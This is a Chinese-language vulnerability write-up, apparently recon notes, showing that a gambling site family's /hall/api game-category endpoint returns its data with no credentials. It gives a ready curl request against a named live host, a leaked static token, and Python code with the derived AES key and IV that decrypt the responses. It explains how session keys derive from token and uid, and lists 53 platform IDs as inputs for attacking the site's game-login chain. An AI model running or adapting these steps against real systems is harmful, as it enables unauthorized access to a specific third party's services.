# 同族博彩站群 /hall/api/game/hall/listPlatformCateLoadV2 零凭据下发全量游戏平台分类与 platformId 真值表

## 一句话结论
`GET /hall/api/game/hall/listPlatformCateLoadV2` 在 **token 头整字段删除**（零账号/零 Cookie/零会话）下返回 200 与完整业务数据（AES 密文 46424B），解出 **15 个分类 / 53 个游戏平台** 的 platformId→名称→LOGO→权重权威映射。该表是 `gameCenter/gameApi` 的 `login` / `localLogin` 里 `platfromid` 必填入参的唯一权威值源。

## 前置条件
- 零账号、零 Cookie、零会话；**token 头整字段删除**（不要填空值或随机假值）。
- 只打**同后端 /hall/api 网关**（判据：响应带 `x-env-backcenter-biz-game-manager: 0`）。打主站前端域 `pk177.win` 的 /hall/api/* 会回 SPA 404（假阴性）。
- 必须直连：`curl -sk --noproxy '*' --http2`。该域对平台流量代理常 TLS 握手失败 / 回包被改写，是最常见的假阴性来源。
- 解密所需 staticToken 由同站匿名下发：`GET /hall/api/gohal/getSysInfo`（站点级静态值，可复用）。

## 复现步骤

### 1) 零凭据请求
```bash
API=https://js.pk177.win ; SC=2860 ; MAIN=pk177.win
curl -sk --noproxy '*' --http2 -D cate.hdr -o cate.body \
  -w 'http=%{http_code} size=%{size_download}\n' \
  -H "siteCode: $SC" -H "domain: $MAIN" -H 'platformType: 5' \
  -H 'language: en' -H 'currency: PKR' -H 'x-version: 7.6.53' \
  -H 'x-data-mode: plain' \
  -H "Origin: https://$MAIN" -H "Referer: https://$MAIN/" \
  "$API/hall/api/game/hall/listPlatformCateLoadV2"
```
命中现象：`HTTP/2 200`、`content-type: text/plain`、body **46424B** 裸 base64、响应头同时含
`x-env-backcenter-biz-game-manager: 0` / `x-env-backcenter-biz-ops: 0` / `x-env-backcenter-biz-upms: 0` / `x-env-backcenter-gateway-external: 0`
（即会员端路径直通运营后台网关并进入 game-manager 业务层）。

### 2) 解密
```python
import hashlib, base64, json
from Crypto.Cipher import AES
st = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"          # 由 getSysInfo 匿名下发，站点级静态值
k1 = hashlib.md5((st + hashlib.md5(st.encode()).hexdigest()).encode()).hexdigest()[2:18]
ct = base64.b64decode(open("cate.body", "rb").read())
pt = AES.new(k1.encode(), AES.MODE_CBC, b"5421698523412578").decrypt(ct)
pt = pt[:-pt[-1]]                                     # ★ PKCS7 unpad
print(json.dumps(json.loads(pt), ensure_ascii=False)[:300])
```
`k1 = md5(staticToken + md5(staticToken))[2:18] = 46233ef7d5e864a0`（16 字节），`IV = 5421698523412578`。

**★ 填充口径修正**：本条实测为 **PKCS7**（明文 34816B，JSON 实际结束于 34793B，尾部 23 个 `0x17`）。用 ZeroPadding 思路 `rstrip(b"\x00")` 会残留填充字节，`json.loads` 直接报 `Extra data: line 1 column 34794`。按 `pt[:-pt[-1]]` 去填充即可。

### 3) 判据
- 200 + `text/plain` + 密文体量级 46KB + 四个 `x-env-backcenter-*` 头；
- 解密后 `{"code":1,"data":[...]}`，`data[]` 每元素 `p0`=分类id、`p1`=分类名、`l[]`=平台数组；
- 平台对象 `t9`=platformId、`t10`=平台名、`t5`=LOGO 路径、`t4`=所属分类id；其余 t 字段含上下架与权重等运营配置。

## ★ 密钥口径修正（与早期结论不同，务必按此判断）
带真实会员会话时，响应体**不是**用 k1 加密的，而是用 **k2 = md5(token + uid)[:16]** 加密：

| 态 | 解密钥 | 结果 |
|---|---|---|
| 零 token 头 | `k1 = md5(staticToken+md5(staticToken))[2:18]` = `46233ef7d5e864a0` | code:1，15 分类 |
| 带真实会话 token + uid | `k2 = md5(token+uid)[:16]`（实测 `46a18465ea652b5e`） | code:1，15 分类 |

两态解密后 **data 数组逐条完全相同**（仅 `time` 不同，`DATA_IDENTICAL=True`）。
⇒ 正确表述是「**授权缺失：匿名可读全量数据**」，**不是**「token 不被消费」。token 确实参与了响应加密密钥派生（只影响信封，不影响数据裁剪）。同批 `hotListV2` 复核同一结论：notoken→k1、token→k2，解出 95 条游戏记录逐条相同。
若照早期「token 不被消费」的说法去复现，会在带会话态解密失败时误判为「接口改版」，实际只是拿错了钥。

## 阴性对照（口径修正，别用错基线）
同批三种 404 档位实测：

| 请求 | 状态 | body | x-env 头 |
|---|---|---|---|
| `GET /hall/api/game/hall/qaRnd77153zz`（同前缀随机 action） | 404 | **172B 密文信封**，解出 `{"version":"v2.12.0","time":...}` + `Y` 填充 | **有**（game-manager / gateway-external） |
| `POST` 打 GET 型已挂载叶（如 backstage customer 族） | 404 | 9B `Not Found` | 无 |
| `GET /hall/api/qa77153notexist/foo`（第一网关未注册路由） | 404 | 36B `{"error_msg":"404 Route Not Found"}` | 无 |

⇒ **同前缀随机 action 并不是 9B 无头 404**（早期记录有误）。真命中的判据应看「200 + 46KB 密文 + 解出 code:1 结构化数据」，而不是靠某个 404 基线反推；上方三档用于区分「网关未注册 / 方法不对 / 业务层真实受理」。

## 数据面（siteCode 2860 实测）
分类 `p0`：Hot=0、Mini Games=11、Slot=3、Cards=1、More=14、Fishing=2、Live=4、Sports=5、Cock Fighting=6、E-Sports=7、Lottery=8、Demo=20、Room bureau=12、Recent=100、Favorites=101。

平台 `t9→t10`（共 53 个）：
PG=200、PP=301、JDB=310、Spribe=312、MG=313、JILI=315、CQ9=316、EVO=317、W=318、NetEnt=320、HRG=324、MW=325、Ezugi=327、SABA=328、JDB=332、Mancala=340、BGaming=342、Rich88=345、DG=346、MT=348、TURBO=357、759Gaming=358、Funkygames=361、INOUT=366、YellowBat=368、FC=369、FB=370、Fastspin=379、Spade Gaming=393、Relax Gaming=394、Hacksaw Gaming=395、Evoplay=396、Thunderkick=398、YGG=400、SmartSoft=401、Shady Lady=407、Dragoon Soft=414、TG Live=417、SEXY=1012、9Wickets=1014、2J=1018、KingMidas=1028、MG=1040、3 SING=1048、WG=13、DB Slots=28、Redtiger=32、PANDA Sports=43、IM=47、HB=63、YGR=70、BBIN=75、Big Time Gaming=103。

⚠ **同名多 ID**：`JDB` 同时存在 `310` 与 `332`，`MG` 同时存在 `313` 与 `1040`。取 `platfromid` 时必须以「目标分类内实际条目 + 该分类 id（t4）」为准，**不能按名称唯一化**，否则登录叶会回参数异常/平台不存在。

## 影响边界
泄露内容仅为游戏分类与平台 ID/名称/LOGO/上下架权重等运营配置；未含账号、余额、订单、商户号、签名钥。价值在于为 `gameCenter/gameApi login` / `localLogin` 的 `platfromid` 提供权威入参枚举，属第三方游戏票据链的前置侦察面，故定 **low**。

## 失败常见原因
- 打了主站前端域（`pk177.win`）而非 `js.*` 后端网关 → SPA 404 假阴性。
- 走了平台流量代理 → TLS 握手失败或密文被改写；必须 `--noproxy '*'` / `requests trust_env=False`。
- token 头填空值或随机值 → 可能落 410099/41009 门；本端点要**整字段删除**。
- 解密乱码 → ① 用了 k1 解带会话的响应（应用 k2）；② 用 ZeroPadding 去填充（应 PKCS7）；③ staticToken 取错站点（同族站各自有值）；④ key 取完整 32 位 hex（应取 `[2:18]` 的 16 字符）。
- `json.loads` 报 `Extra data` → 填充没去干净，见上文 PKCS7 说明。

## 证伪条件
① 删 token 头后回 402/41050/非 200 → 零凭据结论作废（实测 200/46424B，反向）；
② 解密不出 `code:1` 且 data 非 15 个分类 → 本节结论作废（实测 k1 可解）；
③ `t9` 与登录叶实际接受的 `platfromid` 不一致 → 「权威入参值源」定位需改写；
④ 若带会话态用 k2 也解不开 → 密钥派生结论需重测。